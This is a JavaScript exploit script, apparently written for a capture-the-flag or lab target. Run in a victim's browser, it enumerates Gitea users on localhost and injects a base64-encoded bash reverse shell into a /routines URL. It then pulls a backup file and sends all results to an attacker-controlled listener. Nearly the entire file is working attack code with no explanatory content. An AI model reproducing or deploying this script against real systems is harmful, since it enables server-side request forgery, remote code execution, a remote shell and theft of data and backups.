const ATTACKER_SERVER = "http://10.10.15.XXX:5000/"; // Change to your listener IP and port. 5000 is a web server listening for exfiltrated data, NOT THE PORT FOR REVSHELL
const GITEA_HOST = "http://localhost:3000";
const APP_HOST = "http://localhost:5000";

const PROXY_ENABLED = false;
const PROXY_HOST = "http://localhost:8080";

async function sendData(type, data) {
    try {
        const encoded = btoa(String(data));
        const ts = new Date().getTime();
        await fetch(ATTACKER_SERVER + `?marker=${ts}&type=${type}&data=${encoded}`);
    } catch(e) {
        console.log(`[-] sendData error: ${e.message}`);
    }
}

async function exfiltrate() {
    console.log('[+] PHASE 1: Gitea SSRF Enumeration');
    await sendData('log', '[+] PHASE 1: Gitea SSRF Enumeration');
    
    try {
        const giteaResp = await fetch(GITEA_HOST + "/api/v1/users");
        if (giteaResp.ok) {
            const users = await giteaResp.json();
            await sendData('gitea_users', JSON.stringify(users));
            console.log('[+] Leaked Gitea users');
        }
    } catch (e) {
        await sendData('log', `[-] Gitea enum error: ${e.message}`);
    }
    
    try {
        const resp = await fetch(APP_HOST + "/");
        await sendData('log', `[+] localhost:5000 reachable (status: ${resp.status})`);
    } catch (e) {
        await sendData('log', `[-] localhost:5000 not reachable: ${e.message}`);
        return;
    }
    
    console.log('[+] PHASE 2: RCE via Bash Injection on /routines');
    
    const rcePayload = "a[$(echo 'YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNS5YWC81MDAxIDA+JjEK'|base64 -d|bash)]";
    
    try {
        await sendData('log', `[*] Triggering RCE: /routines/${rcePayload}`);
        const rceResp = await fetch(APP_HOST + `/routines/${encodeURIComponent(rcePayload)}`);
        const rceText = await rceResp.text();
        await sendData('rce_response', `Status: ${rceResp.status}, Response: ${rceText.substring(0, 500)}`);
        console.log('[+] RCE triggered');
    } catch (e) {
        await sendData('log', `[-] RCE error: ${e.message}`);
    }
    
    console.log('[+] PHASE 3: Backup Exfiltration');
    await sendData('log', '[+] PHASE 3: Backup exfiltration');
    
    
    try {
        const backupResp = await fetch(APP_HOST + "/routines/1");
        if (backupResp.ok) {
            const backupJSON = await backupResp.json();
            if (backupJSON.data) {
                await sendData('backup_base64', backupJSON.data);
                await sendData('log', `[+] Backup exfiltrated: ${backupJSON.filename} (${backupJSON.size} bytes)`);
                console.log('[+] Backup received');
            } else {
                await sendData('log', `[-] Backup endpoint returned no data`);
            }
        } else {
            await sendData('log', `[-] Backup request failed: ${backupResp.status}`);
        }
    } catch (e) {
        await sendData('log', `[-] Backup exfil error: ${e.message}`);
    }
    
    await sendData('log', '[+] Exploitation complete');
}

exfiltrate().catch(console.error);
